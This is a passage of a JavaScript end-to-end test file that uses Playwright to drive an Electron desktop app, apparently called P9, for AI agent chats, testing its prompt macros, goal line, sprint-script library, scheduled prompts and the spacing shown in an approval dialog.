  await lead.locator('> .pcard .sp-row[data-sprint-open="w-1"]').waitFor({ state: 'attached', timeout: 5000 });
  assert.deepEqual(errors, []);
});

const fake = path.join(root, 'test/fake-acp-agent.mjs');
const call = (instance, route, method = 'GET', body) => http({ socketPath: path.join(instance.state, 'daemon.sock'), route, method,
  headers: { ...authenticated(instance.credentials), ...(body === undefined ? {} : { 'content-type': 'application/json', 'x-p9-op': randomUUID() }) },
  body: body === undefined ? undefined : JSON.stringify(body) }).then((r) => ({ status: r.status, body: r.text ? JSON.parse(r.text) : {} }));

test('U11 card on the real daemon: a prompt macro sent from the card carries its id and becomes the last run; the goal line is kept, never sent', { timeout: 180000 }, async (t) => {
  const instance = await daemon(t, undefined, false, async () => ({ args: ['--acp-override', fake] }));
  const project = (await call(instance, '/projects', 'POST', { name: 'Shop', work: { kind: 'p9' } })).body.project.id;
  const chat = (await call(instance, '/chat', 'POST', { provider: 'claude', project })).body.conversation;
  const ask = randomUUID(), build = randomUUID();
  assert.equal((await call(instance, `/projects/${project}/macros/${ask}`, 'PUT', { name: 'Review diff', kind: 'prompt', text: 'Review the open diff' })).status, 200);
  assert.equal((await call(instance, `/projects/${project}/macros/${build}`, 'PUT', { name: 'Build', kind: 'command', command: 'true' })).status, 200);
  // The route's own checks: a macro id that is not an id is refused; Output of a macro not running is 409.
  assert.equal((await call(instance, `/chat/${chat}/prompt`, 'POST', { text: 'x', macro: 'not-an-id' })).status, 400);
  assert.equal((await call(instance, `/chat/${chat}/macros/${build}/output`, 'POST', {})).body.error, 'not-running');

  // #645 B6, B8: Dev Focus off; a sprint being prepared (Sprint Setup opens its script library); the list unreadable at first.
  const file = readdirSync(instance.directory, { recursive: true }).map(f => path.join(instance.directory, f)).find(f => f.endsWith(path.join('projects', project, 'macros.json')));
  assert.ok(file, 'no macros.json under the test home');
  assert.equal((await call(instance, `/projects/${project}/sprints`, 'POST', { title: 'S1' })).status, 201);
  await rename(file, file + '.bak'); await mkdir(file);
  const readable = async () => { if ((await stat(file)).isDirectory()) { await rmdir(file); await rename(file + '.bak', file); } };
  const profile = path.join(await mkdtemp(path.join(os.tmpdir(), 'p9-macro-card-live-')), 'profile');
  await mkdir(profile, { recursive: true });
  await writeFile(path.join(profile, 'p9-settings.json'), JSON.stringify({ zoom: 1, closeOnSend: false, focus: { chat: true, dev: false, mission: true }, name: '' }));
  await versionSeen(profile); // with a settings file the window is not new, so it would open What's new over the chat
  const env = { ...process.env }; delete env.ELECTRON_RUN_AS_NODE;
  const app = await _electron.launch({ args: [path.join(root, 'apps/desktop/start.cjs'), '--state', instance.state, '--user-data-dir=' + profile], env, chromiumSandbox: true, timeout: 20000 });
  const proc = app.process();
  t.after(async () => { await Promise.race([app.close(), new Promise((resolve) => setTimeout(resolve, 15000))]); proc.kill(); });
  const page = await app.firstWindow();
  const errors = []; page.on('pageerror', (error) => errors.push(error.message));
  await sizeTo(app, 2000, 900);
  await page.locator('#dataNote', { hasText: 'Chat live' }).waitFor({ timeout: 20000 });
  const zone = page.locator(`#navList [data-zone="${project}"]`);
  const openChat = async () => { await zone.locator(`[data-proj="${project}"]`).waitFor({ timeout: 15000 });
    if (await zone.locator(`[data-chat="${chat}"]`).count() === 0) await zone.locator(`[data-toggle="${project}"]`).click();
    await zone.locator(`[data-chat="${chat}"]`).click({ timeout: 10000 }); };
  await openChat();
  const card = page.locator(`.pane[data-id="${chat}"] > .pcard`), menu = page.locator('.lp-menu.pc-menu');
  await t.test('#645 B6: a first read of the macros that failed is read again on its own, with no click', async () => {
    await card.locator('.pc-why', { hasText: 'did not load' }).waitFor({ state: 'attached', timeout: 15000 });
    await readable();
    await card.locator('.pc-main[data-pc-run]').waitFor({ timeout: 15000 });
  });
  await readable();
  if (!await card.locator('.pc-main[data-pc-run]').count()) { await card.locator('[data-pc-menu]').click(); await page.keyboard.press('Escape'); } // so the rest runs on code without the B6 fix
  await card.locator('.pc-main[data-pc-run]').waitFor({ timeout: 15000 });
  assert.equal(await card.locator('.pc-main').innerText(), 'Review diff', 'with no last run, the first macro is the split button');
  // The welcome card is up in a fresh window: the card sits beside it and may fold. Open it as a person would.
  if (await card.getAttribute('data-folded') === 'true') { await card.locator('[data-sprint-fold]').click(); await page.locator(`.pane[data-id="${chat}"] > .pcard[data-folded="false"]`).waitFor({ timeout: 5000 }); }

  // The goal line: kept for the chat, read back by a new window, and not in anything sent to the agent.
  await card.locator('input[name=pcGoal]').fill('Ship the card');
  await card.locator('input[name=pcGoal]').press('Enter');
  for (const end = Date.now() + 10000; (await call(instance, `/chat/${chat}/macro-runs`)).body.goal !== 'Ship the card'; await new Promise(r => setTimeout(r, 200)))
    assert.ok(Date.now() < end, 'the goal line was not saved');
  const runs = (await call(instance, `/chat/${chat}/macro-runs`)).body;
  if (runs.refused) { assert.equal(runs.refused, 'macros-need-tmux'); await card.locator('[data-refused]').waitFor({ timeout: 5000 }); }
  await shotAt(page, app, runs.refused ? 'macro-card-live-refused' : 'macro-card-live');
  await t.test('#645 B7: a goal save the daemon refuses keeps the edit in the box; a retry is kept', async () => {
    const goal = card.locator('input[name=pcGoal]');
    await goal.evaluate(i => { i.focus(); i.value = 'Ship\u0007it'; i.dispatchEvent(new Event('input', { bubbles: true })); i.dispatchEvent(new Event('change', { bubbles: true })); });
    await page.locator('#toasts', { hasText: 'The goal line was not saved' }).waitFor({ state: 'attached', timeout: 10000 });
    assert.equal(await goal.inputValue(), 'Ship\u0007it', 'the refused edit was thrown away');
    await goal.fill('Ship it'); await goal.press('Enter');
    for (const end = Date.now() + 10000; (await call(instance, `/chat/${chat}/macro-runs`)).body.goal !== 'Ship it'; await new Promise(r => setTimeout(r, 200)))
      assert.ok(Date.now() < end, 'the retry was not saved');
  });
  const goalNow = async () => (await call(instance, `/chat/${chat}/macro-runs`)).body.goal;
  await t.test('#645 R2-4: goal saves keep the last edit: an edit back to the saved line while another save is on its way wins', async () => {
    const goal = card.locator('input[name=pcGoal]');
    await goal.fill('Order A'); await goal.press('Enter');
    for (const end = Date.now() + 10000; await goalNow() !== 'Order A'; await new Promise(r => setTimeout(r, 200))) assert.ok(Date.now() < end, 'Order A was not saved');
    await goal.evaluate(i => { for (const v of ['Order B', 'Order A']) { i.value = v; i.dispatchEvent(new Event('input', { bubbles: true })); i.dispatchEvent(new Event('change', { bubbles: true })); } });
    await new Promise(r => setTimeout(r, 2500));
    assert.deepEqual([await goalNow(), await goal.inputValue()], ['Order A', 'Order A'], 'the edit made while Order B was on its way was lost');
  });
  await t.test('#645 R2-4: Enter saves an unchanged draft again after a refusal', async () => {
    const goal = card.locator('input[name=pcGoal]');
    await page.evaluate(() => { window.__goalToasts = 0; new MutationObserver(ms => { for (const m of ms) for (const n of m.addedNodes) if (n.textContent?.includes('The goal line was not saved')) window.__goalToasts += 1; }).observe(document.querySelector('#toasts'), { childList: true }); });
    await goal.evaluate(i => { i.focus(); i.value = 'Order\u0007C'; i.dispatchEvent(new Event('input', { bubbles: true })); i.dispatchEvent(new Event('change', { bubbles: true })); });
    await page.waitForFunction(() => window.__goalToasts >= 1, null, { timeout: 10000 });
    await goal.focus(); await goal.press('Enter');
    await page.waitForFunction(() => window.__goalToasts >= 2, null, { timeout: 10000 }).catch(() => {});
    assert.equal(await page.evaluate(() => window.__goalToasts), 2, 'Enter on the refused draft sent nothing');
    await goal.fill('Ship it'); await goal.press('Enter');
    for (const end = Date.now() + 10000; await goalNow() !== 'Ship it'; await new Promise(r => setTimeout(r, 200))) assert.ok(Date.now() < end, 'Ship it was not saved again');
  });

  await card.locator('.pc-main[data-pc-run]').click();
  let user;
  for (const end = Date.now() + 15000; !(user = (await call(instance, `/chat/events?after=0&wait=0&only=${chat}`)).body.events.find(e => e.type === 'user')); await new Promise(r => setTimeout(r, 200)))
    assert.ok(Date.now() < end, 'the prompt macro sent nothing');
  assert.deepEqual([user.data.text, user.data.macro], ['Review the open diff', ask], 'the send does not carry its macro');
  assert.equal(JSON.stringify(user.data).includes('Ship the card'), false, 'the goal line went to the agent');
  // The last-run mark is written once the prompt route has its answer, just after the user event.
  for (const end = Date.now() + 10000; (await call(instance, `/projects/${project}/macros`)).body.last !== ask; await new Promise(r => setTimeout(r, 200)))
    assert.ok(Date.now() < end, 'the prompt macro is not the last-run one');
  await shotAt(page, app, 'macro-card-live-sent');
  await t.test('#645 B8: Open in Dev Focus is off while Dev Focus is off; Sprint Setup opens the sprint-script library', async () => {
    await card.locator('[data-pc-menu]').click(); await menu.waitFor({ timeout: 5000 });
    assert.equal(await menu.locator('[data-pc-dev]').isDisabled(), true, 'Open in Dev Focus is live with Dev Focus off');
    await menu.locator('[data-pc-setup]').click();
    await page.locator('#pjScripts h2', { hasText: 'Sprint scripts: S1' }).waitFor({ timeout: 10000 });
    await shotAt(page, app, 'macro-card-live-setup');
    await page.keyboard.press('Escape');
  });
  await t.test('#645 B1: an entry edited outside P9 shows what it sends after a reload, before it can be sent', async () => {
    await writeFile(file, (await readFile(file, 'utf8')).replace('Review the open diff', 'Review every file'));
    await page.reload();
    await page.locator('#dataNote', { hasText: 'Chat live' }).waitFor({ timeout: 20000 });
    await openChat();
    await card.locator('.pc-main[data-pc-check]').click({ timeout: 15000 });
    await menu.waitFor({ timeout: 5000 });
    assert.match(await menu.locator(`[data-pc-item="${ask}"]`).innerText(), /Review diff\s*Changed outside P9\s*Review every file/);
    await shotAt(page, app, 'macro-card-live-untrusted');
    await page.keyboard.press('Escape');
  });
  await t.test('#645 R2-2: a prompt macro deleted outside P9 and sent from the split button refreshes the list and the button', async () => {
    assert.equal((await call(instance, `/projects/${project}/macros/${ask}`, 'PUT', { name: 'Review diff', kind: 'prompt', text: 'Review the open diff' })).status, 200);
    await page.reload(); await page.locator('#dataNote', { hasText: 'Chat live' }).waitFor({ timeout: 20000 }); await openChat();
    await card.locator('.pc-main[data-pc-run]', { hasText: 'Review diff' }).waitFor({ timeout: 15000 });
    await writeFile(file, JSON.stringify(JSON.parse(await readFile(file, 'utf8')).filter(m => m.id !== ask), null, 2) + '\n');
    await card.locator('.pc-main[data-pc-run]').click();
    await card.locator('.pc-main', { hasText: 'Build' }).waitFor({ timeout: 10000 }).catch(() => {});
    assert.equal(await card.locator('.pc-main').innerText(), 'Build', 'the deleted macro stayed on the split button');
  });
  await t.test('#645 r6 2: a queued prompt macro that runs after its chat moved updates the Last run on another pane of the project it was sent from, with no menu opened', async () => {
    const note = randomUUID(), chat2 = (await call(instance, '/chat', 'POST', { provider: 'claude', project })).body.conversation;
    assert.equal((await call(instance, `/projects/${project}/macros/${note}`, 'PUT', { name: 'Note', kind: 'prompt', text: 'Note the plan' })).status, 200);
    // Both Shop chats side by side: the second's split button shows Build, the first Shop entry.
    await zone.locator(`[data-chat="${chat2}"]`).click({ timeout: 15000 }); await openChat();
    await page.locator('#chats .pane [data-tool="split"]').first().click();
    const other = page.locator(`#chats .pane[data-id="${chat2}"] > .pcard .pc-main`);
    await other.filter({ hasText: 'Build' }).waitFor({ timeout: 15000 });
    // The first chat busy (the fake agent waits for a go file), Note queued behind its turn, then the chat moved to Yard.
    const from = (await call(instance, '/chat/events?after=0&wait=0')).body.cursor;
    assert.ok((await call(instance, `/chat/${chat}/prompt`, 'POST', { text: 'gate' })).status < 300);
    for (const end = Date.now() + 15000; !(await call(instance, `/chat/events?after=${from}&wait=0&only=${chat}`)).body.events.some(e => e.data?.content?.text === 'gating'); await new Promise(r => setTimeout(r, 200)))
      assert.ok(Date.now() < end, 'the gate turn did not start');
    const rev = (await call(instance, `/projects/${project}/macros`)).body.macros.find(m => m.id === note).rev;
    assert.equal((await call(instance, `/chat/${chat}/prompt`, 'POST', { text: 'Note the plan', macro: note, rev, when: 'queue' })).status, 202);
    const yard = (await call(instance, '/projects', 'POST', { name: 'Yard', work: { kind: 'p9' } })).body.project.id;
    assert.equal((await call(instance, `/chat/${chat}/project`, 'POST', { project: yard })).status, 200);
    const dirs = [instance.workspace, ...readdirSync(instance.directory, { recursive: true }).filter(f => f.endsWith(path.join('projects', project, 'files'))).map(f => path.join(instance.directory, f))];
    await Promise.all(dirs.map(d => writeFile(path.join(d, 'go'), '')));
    try {
      for (const end = Date.now() + 15000; (await call(instance, `/projects/${project}/macros`)).body.last !== note; await new Promise(r => setTimeout(r, 200)))
        assert.ok(Date.now() < end, 'Note did not become Shop\'s Last run');
      await other.filter({ hasText: 'Note' }).waitFor({ timeout: 10000 }).catch(() => {});
      assert.equal(await other.innerText(), 'Note', 'the other Shop pane kept a stale Last run');
      assert.equal(await menu.count(), 0);
    } finally {
      for (const end = Date.now() + 15000; Date.now() < end && (await call(instance, `/chat/events?after=${from}&wait=0&only=${chat}`)).body.events.filter(e => e.type === 'turn-end').length < 2; await new Promise(r => setTimeout(r, 200)));
      await Promise.all(dirs.map(d => rm(path.join(d, 'go'), { force: true })));
      await page.locator('#chats .pane [data-tool="split"]').first().click();
    }
  });
  await t.test('#645 R2-5: Sprint Setup in a project with no sprint opens the script library, which is for any project', async () => {
    const garden = (await call(instance, '/projects', 'POST', { name: 'Garden', work: { kind: 'p9' } })).body.project.id;
    assert.equal((await call(instance, `/projects/${garden}/macros/${randomUUID()}`, 'PUT', { name: 'Water', kind: 'prompt', text: 'Water the beds' })).status, 200);
    assert.equal((await call(instance, '/sprint-scripts', 'POST', { save: { name: 'nightly-check', command: '/usr/bin/true', point: 'after-close' } })).status, 200);
    assert.equal((await call(instance, `/chat/${chat}/project`, 'POST', { project: garden })).status, 200);
    await card.locator('.pc-main', { hasText: 'Water' }).waitFor({ timeout: 15000 });
    await card.locator('[data-pc-menu]').click(); await menu.waitFor({ timeout: 5000 });
    await menu.locator('[data-pc-setup]').click();
    await page.locator('#pjScripts [data-ss-sec="library"]', { hasText: 'nightly-check' }).waitFor({ timeout: 10000 });
    assert.equal(await page.locator('#pjScripts h2').innerText(), 'Your script library');
    await shotAt(page, app, 'macro-card-live-library');
    // #645 fresh 4: with no sprint, the library's own Save and Remove work, and both writes are kept.
    const dlg = page.locator('#pjScripts'), said = dlg.locator('[data-ss-said]');
    await dlg.locator('[name=name]').fill('weekly-check'); await dlg.locator('[name=command]').fill('/usr/bin/true');
    await dlg.locator('[name=point]').selectOption('after-close');
    await dlg.locator('[data-ss="savelib"]').click();
    await said.filter({ hasText: 'In your library: weekly-check.' }).waitFor({ timeout: 10000 }).catch(() => {});
    assert.equal(await said.innerText(), 'In your library: weekly-check.', 'Save to library did nothing with no sprint');
    await page.keyboard.press('Escape');
    const gz = page.locator(`#navList [data-zone="${garden}"]`); // Sprint Setup opened Garden's page: back to the chat
    if (await gz.locator(`[data-chat="${chat}"]`).count() === 0) await gz.locator(`[data-toggle="${garden}"]`).click();
    await gz.locator(`[data-chat="${chat}"]`).click({ timeout: 10000 });
    await card.locator('[data-pc-menu]').click(); await menu.waitFor({ timeout: 5000 });
    await menu.locator('[data-pc-setup]').click();
    await dlg.locator('[data-ss-row="library"][data-name="weekly-check"]').waitFor({ timeout: 10000 });
    await dlg.locator('[data-ss-row="library"][data-name="nightly-check"] [data-ss="librm"]').click();
    await said.filter({ hasText: 'Removed from your library: nightly-check.' }).waitFor({ timeout: 10000 }).catch(() => {});
    assert.match(await said.innerText(), /^Removed from your library: nightly-check\./, 'Remove did nothing with no sprint');
    assert.deepEqual((await call(instance, '/sprint-scripts')).body.library.map(r => r.name), ['weekly-check'], 'the library the daemon kept');
    await page.keyboard.press('Escape');
  });
  assert.deepEqual(errors, []);
});

// #650 r1 B3: an approval's text keeps every space as it was sent (white-space: pre-wrap), so a quoted argument with
// two spaces in it reads as it will run.
// O140: the person schedules a prompt from the card's menu; the card lists it with its next time and pauses, resumes and
// removes it, each read back from the daemon.
test('O140 card: Schedule a prompt… adds a repeat the card lists with its next time; Pause, Resume and Remove act on the daemon', { timeout: 150000 }, async (t) => {
  const instance = await daemon(t, undefined, false, async () => ({ args: ['--acp-override', fake] }));
  const project = (await call(instance, '/projects', 'POST', { name: 'Shop', work: { kind: 'p9' } })).body.project.id;
  const chat = (await call(instance, '/chat', 'POST', { provider: 'claude', project })).body.conversation;
  assert.equal((await call(instance, `/projects/${project}/macros/${randomUUID()}`, 'PUT', { name: 'Build', kind: 'command', command: 'true' })).status, 200);
  const profile = path.join(await mkdtemp(path.join(os.tmpdir(), 'p9-macro-card-sched-')), 'profile');
  await mkdir(profile, { recursive: true });
  await writeFile(path.join(profile, 'p9-settings.json'), JSON.stringify({ zoom: 1, closeOnSend: false, focus: { chat: true, dev: false, mission: true }, name: '' }));
  await versionSeen(profile);
  const env = { ...process.env }; delete env.ELECTRON_RUN_AS_NODE;
  const app = await _electron.launch({ args: [path.join(root, 'apps/desktop/start.cjs'), '--state', instance.state, '--user-data-dir=' + profile], env, chromiumSandbox: true, timeout: 20000 });
  const proc = app.process();
  t.after(async () => { await Promise.race([app.close(), new Promise((resolve) => setTimeout(resolve, 15000))]); proc.kill(); });
  const page = await app.firstWindow();
  const errors = []; page.on('pageerror', (error) => errors.push(error.message));
  await page.locator('#dataNote', { hasText: 'Chat live' }).waitFor({ timeout: 20000 });
  const zone = page.locator(`#navList [data-zone="${project}"]`);
  await zone.locator(`[data-proj="${project}"]`).waitFor({ timeout: 15000 });
  if (await zone.locator(`[data-chat="${chat}"]`).count() === 0) await zone.locator(`[data-toggle="${project}"]`).click();
  await zone.locator(`[data-chat="${chat}"]`).click({ timeout: 10000 });
  const card = page.locator(`.pane[data-id="${chat}"] > .pcard`), menu = page.locator('.lp-menu.pc-menu'), dlg = page.locator('#schDlg');
  await card.locator('.pc-main[data-pc-run]').waitFor({ timeout: 15000 });
  // A card that would cover the text folds itself; opening it is the user's choice, as here, and its Scheduled rows show.
  if (await card.getAttribute('data-folded') === 'true') await card.locator('[data-sprint-fold]').click();
  await page.locator(`.pane[data-id="${chat}"] > .pcard[data-folded="false"]`).waitFor({ timeout: 5000 });
  assert.equal(await card.locator('.pc-sch').count(), 0, 'a chat with no schedules showed a Scheduled row');
  await card.locator('[data-pc-menu]').click(); await menu.waitFor({ timeout: 5000 });
  await menu.locator('[data-pc-sched]').click();
  await dlg.waitFor({ timeout: 5000 });
  // Nothing written: refused in the form, nothing sent.
  await dlg.locator('button:not([type])').click();
  assert.equal(await dlg.locator('.err').innerText(), 'Write the prompt it sends.');
  await dlg.locator('textarea[name=text]').fill('Check the nightly and say what broke');
  await dlg.locator('.mf-seg label:has-text("Repeat")').click(); // the segment's label takes the click (its radio is hidden)
  assert.equal(await dlg.locator('[data-sch-once]').isHidden(), true, 'Repeat still showed the time to send it once');
  await dlg.locator('input[name=every]').fill('30');
  await shotAt(page, app, 'o140-schedule-dialog');
  await dlg.locator('button:not([type])').click();
  await dlg.waitFor({ state: 'hidden', timeout: 10000 });
  const row = card.locator('.pc-sch');
  await row.waitFor({ timeout: 10000 });
  const kept = (await call(instance, `/chat/${chat}/schedules`)).body.schedules;
  assert.deepEqual(kept.map((x) => [x.text, x.everyMinutes, x.by, x.paused]), [['Check the nightly and say what broke', 30, 'you', false]], JSON.stringify(kept));
  assert.match(await row.innerText(), /every 30 min · next \S/);
  // The prompt and its timing take the card's width, each on one line; the buttons sit on their own line below.
  const lines = await row.evaluate((li) => [...li.querySelectorAll('.sp-main > *')].map((e) => e.getBoundingClientRect().height < parseFloat(getComputedStyle(e).fontSize) * 2));
  assert.deepEqual(lines, [true, true], 'one line each for the prompt and its timing');
  await shotAt(page, app, 'o140-scheduled-row');
  await row.locator('[data-sch-pause]').click();
  await row.locator('[data-sch-pause]', { hasText: 'Resume' }).waitFor({ timeout: 10000 });
  assert.equal((await call(instance, `/chat/${chat}/schedules`)).body.schedules[0].paused, true, 'Pause did not reach the daemon');
  assert.match(await row.innerText(), /Paused/);
  await row.locator('[data-sch-pause]').click();
  await row.locator('[data-sch-pause]', { hasText: 'Pause' }).waitFor({ timeout: 10000 });
  assert.equal((await call(instance, `/chat/${chat}/schedules`)).body.schedules[0].paused, false, 'Resume did not reach the daemon');
  await row.locator('[data-sch-remove]').click();
  await row.waitFor({ state: 'detached', timeout: 10000 });
  assert.deepEqual((await call(instance, `/chat/${chat}/schedules`)).body.schedules, []);
  assert.deepEqual(errors, []);
  console.log('PASS O140 card: scheduled from the menu (every 30 min), listed with its next time, paused, resumed and removed on the daemon');
});

test('U11 PR6a desktop: an approval keeps two spaces inside a quoted argument (dark, light)', { timeout: 120000 }, async (t) => {
  const profile = await mkdtemp(path.join(os.tmpdir(), 'p9-macro-card-'));
  const env = { ...process.env, P9_SAMPLE_DATA: '1' }; delete env.ELECTRON_RUN_AS_NODE;
  const app = await _electron.launch({ args: [path.join(root, 'apps/desktop/start.cjs'), '--user-data-dir=' + profile], env, timeout: 15000 });
  t.after(async () => { await app.close(); await rm(profile, { recursive: true, force: true }); });
  const page = await app.firstWindow({ timeout: 15000 });
  await shellReady(page, { timeout: 15000 });
  await page.evaluate(() => window.__setup({ writable: false }));
  await page.addStyleTag({ content: '#toasts,#cards{display:none!important}' });
  const command = 'cp "two  spaces.txt" "/tmp/out  dir/"';
  const title = 'Run a command in this chat\'s folder.\nCommand: ' + JSON.stringify(command) + '\nFolder: "/tmp"';
  await page.evaluate(title => window.__sprint.set('s-claude-1', { pending: 'approval', events: [{ t: 'approval', title, diff: [], options: [['allow', 'Allow once', 'allow_once'], ['reject', 'Reject', 'reject_once']] }] }), title);
  const shown = page.locator('#chats .pane[data-id="s-claude-1"] .pending h4');
  await shown.waitFor({ timeout: 5000 });
  assert.equal(await shown.innerText(), title, 'the approval reads exactly as sent: two spaces stay two, each line its own');
  await shotAt(page, app, 'u11-approval-spaces-dark');
  await page.click('#themeBtn'); await page.click('[data-theme-pick="daylight"]'); await page.keyboard.press('Escape');
  await shotAt(page, app, 'u11-approval-spaces-light');
});
